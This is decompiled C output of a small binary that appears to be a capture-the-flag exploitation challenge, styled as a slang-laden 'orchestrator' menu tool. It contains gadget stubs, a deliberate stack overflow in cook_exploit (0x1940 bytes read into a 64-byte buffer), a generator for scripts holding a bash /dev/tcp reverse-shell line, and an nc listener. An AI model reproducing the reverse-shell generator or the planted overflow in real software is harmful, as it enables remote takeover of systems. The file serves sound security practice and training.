
// Function: _init

int _init(EVP_PKEY_CTX *ctx)

{
  int in_EAX;
  
  return in_EAX;
}


// Function: FUN_00401010

void FUN_00401010(void)

{
  (*(code *)PTR_00403f08)();
  return;
}


// Function: entry

void processEntry entry(void)

{
  _start_c();
  return;
}


// Function: _start_c

void _start_c(undefined4 *param_1)

{
  __libc_start_main(main,*param_1,param_1 + 2,_init,_fini,0);
  return;
}


// Function: deregister_tm_clones

/* WARNING: Removing unreachable block (ram,0x004011fd) */
/* WARNING: Removing unreachable block (ram,0x00401209) */

void deregister_tm_clones(void)

{
  return;
}


// Function: register_tm_clones

/* WARNING: Removing unreachable block (ram,0x0040123f) */
/* WARNING: Removing unreachable block (ram,0x0040124b) */

void register_tm_clones(void)

{
  return;
}


// Function: __do_global_dtors_aux

void __do_global_dtors_aux(void)

{
  if (completed_1 == '\0') {
    deregister_tm_clones();
    if (PTR___deregister_frame_info_00403fd8 != (undefined *)0x0) {
      (*(code *)PTR___deregister_frame_info_00403fd8)(&fde_00402618);
    }
    completed_1 = 1;
    return;
  }
  return;
}


// Function: frame_dummy

void frame_dummy(void)

{
  if (PTR___register_frame_info_00403ff0 != (undefined *)0x0) {
    (*(code *)PTR___register_frame_info_00403ff0)(&fde_00402618,object_0);
    register_tm_clones();
    return;
  }
  register_tm_clones();
  return;
}


// Function: read_gadget

void read_gadget(void)

{
  read(0,&DAT_00402000,0);
  return;
}


// Function: useful_gadgets

void useful_gadgets(void)

{
  return;
}


// Function: syscall_gadget

void syscall_gadget(void)

{
  syscall();
  return;
}


// Function: move_rax_rdi

void move_rax_rdi(void)

{
  return;
}


// Function: force_write_import

void force_write_import(void)

{
  write(1,&DAT_00402000,0);
  return;
}


// Function: is_clean

undefined8 is_clean(char *param_1)

{
  int iVar1;
  undefined8 uVar2;
  char *local_10;
  
  local_10 = param_1;
  if (*param_1 == '\0') {
    uVar2 = 0;
  }
  else {
    for (; *local_10 != '\0'; local_10 = local_10 + 1) {
      iVar1 = isalnum((int)*local_10);
      if (((iVar1 == 0) && (*local_10 != '.')) && (*local_10 != '-')) {
        return 0;
      }
    }
    uVar2 = 1;
  }
  return uVar2;
}


// Function: print_banner

void print_banner(void)

{
  printf("\x1b[1;36m");
  puts("###################################################");
  puts("#           P4T4T0RZ ORCHESTRATOR v4.2              #");
  puts("#      \'Catching shells like a Level 100 Boss\'      #");
  printf("###################################################\n\x1b[0m");
  return;
}


// Function: cook_exploit

void cook_exploit(void)

{
  int iVar1;
  char local_98 [64];
  undefined1 local_58 [64];
  FILE *local_18;
  int local_c;
  
  printf("Attacker IP (Your Ohio IP): ");
  read(0,local_58,0x1940);
  printf("Payload name (Sigma script): ");
  fgets(local_98,0x40,stdin);
  strtok(local_98,"\n");
  iVar1 = is_clean(local_98);
  if (iVar1 == 0) {
    puts(">> Major L, stop trying to inject. Get good, lil bro.");
  }
  else {
    local_c = open(local_98,0xc1,0x180);
    if (local_c < 0) {
      puts(">> Major L, file already exists or symlink detected.");
    }
    else {
      local_18 = fdopen(local_c,"w");
      if (local_18 == (FILE *)0x0) {
        close(local_c);
        puts(">> Major L, imagine failing to open a file. Get good, lil bro.");
      }
      else {
        fwrite("#!/bin/bash\n",1,0xc,local_18);
        fwrite("echo \'[+] Skibidi hack activated... stay mad.\'\n",1,0x2f,local_18);
        fprintf(local_18,"bash -i >& /dev/tcp/%s/80 0>&1\n",local_58);
        iVar1 = fileno(local_18);
        iVar1 = fchmod(iVar1,0x1ed);
        if (iVar1 == 0) {
          printf(">> W rizz, %s is ready. Send it to the NPC. No cap.\n",local_98);
        }
        else {
          puts(">> Skill issue during chmod. You\'re throwing.");
        }
        fclose(local_18);
      }
    }
  }
  return;
}


// Function: summon_rizzler

void summon_rizzler(void)

{
  char *local_38;
  char *local_30;
  undefined *local_28;
  undefined8 local_20;
  __pid_t local_c;
  
  puts(">> Opening the Reverse Shell Pit... Waiting for that sweet connection.");
  puts(">> Don\'t be mid, make sure your firewall isn\'t ghosting us.");
  local_c = fork();
  if (local_c == 0) {
    local_38 = "/usr/bin/nc";
    local_30 = "-lvnp";
    local_28 = &DAT_0040233e;
    local_20 = 0;
    execvp("/usr/bin/nc",&local_38);
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  wait((void *)0x0);
  puts("\n>> Connection lost. You\'re actually throwing right now.");
  return;
}


// Function: vibe_check

void vibe_check(void)

{
  int iVar1;
  char *local_88;
  undefined *local_80;
  undefined *local_78;
  char *local_70;
  undefined8 local_68;
  uint local_5c;
  char local_58 [76];
  __pid_t local_c;
  
  printf("Who we vibe checking? (Host/IP): ");
  fgets(local_58,0x40,stdin);
  strtok(local_58,"\n");
  iVar1 = is_clean(local_58);
  if (iVar1 == 0) {
    puts(">> Sus input. Negative aura detected.");
  }
  else {
    printf(">> Checking %s\'s aura...\n",local_58);
    local_c = fork();
    if (local_c == 0) {
      local_88 = "ping";
      local_80 = &DAT_004023f5;
      local_78 = &DAT_004023f8;
      local_70 = local_58;
      local_68 = 0;
      freopen("/dev/null","w",stdout);
      freopen("/dev/null","w",stderr);
      execvp("ping",&local_88);
                    /* WARNING: Subroutine does not return */
      exit(1);
    }
    waitpid(local_c,(int *)&local_5c,0);
    if (((local_5c & 0x7f) == 0) && ((local_5c & 0xff00) == 0)) {
      puts(">> Main character energy detected. Target is live.");
    }
    else {
      puts(">> Negative aura. Target is ghosting us. Skill issue.");
    }
  }
  return;
}


// Function: main

undefined8 main(void)

{
  int iVar1;
  int local_c;
  
  setvbuf(stdout,(char *)0x0,2,0);
  print_banner();
LAB_00401800:
  printf("\n[1] Cook Exploit | [2] Summon Rizzler (Listen) | [3] Vibe Check | [4] Exit\n> ");
  iVar1 = scanf("%d",&local_c);
  if (iVar1 != 1) {
    puts(">> Stop yapping. Use numbers or you\'re cooked.");
    return 0;
  }
  do {
    iVar1 = getchar();
  } while (iVar1 != 10);
  if (local_c == 4) {
    puts(">> Rage quit? Go touch grass. Bye NPC.");
                    /* WARNING: Subroutine does not return */
    exit(0);
  }
  if (local_c < 5) {
    if (local_c == 3) {
      vibe_check();
      goto LAB_00401800;
    }
    if (local_c < 4) {
      if (local_c == 1) {
        cook_exploit();
      }
      else {
        if (local_c != 2) goto LAB_004018a1;
        summon_rizzler();
      }
      goto LAB_00401800;
    }
  }
LAB_004018a1:
  puts(">> Error 404: Brain not found. Bros really need a tutorial...");
  goto LAB_00401800;
}


// Function: _fini

undefined8 _fini(void)

{
  undefined8 in_RAX;
  
  return in_RAX;
}

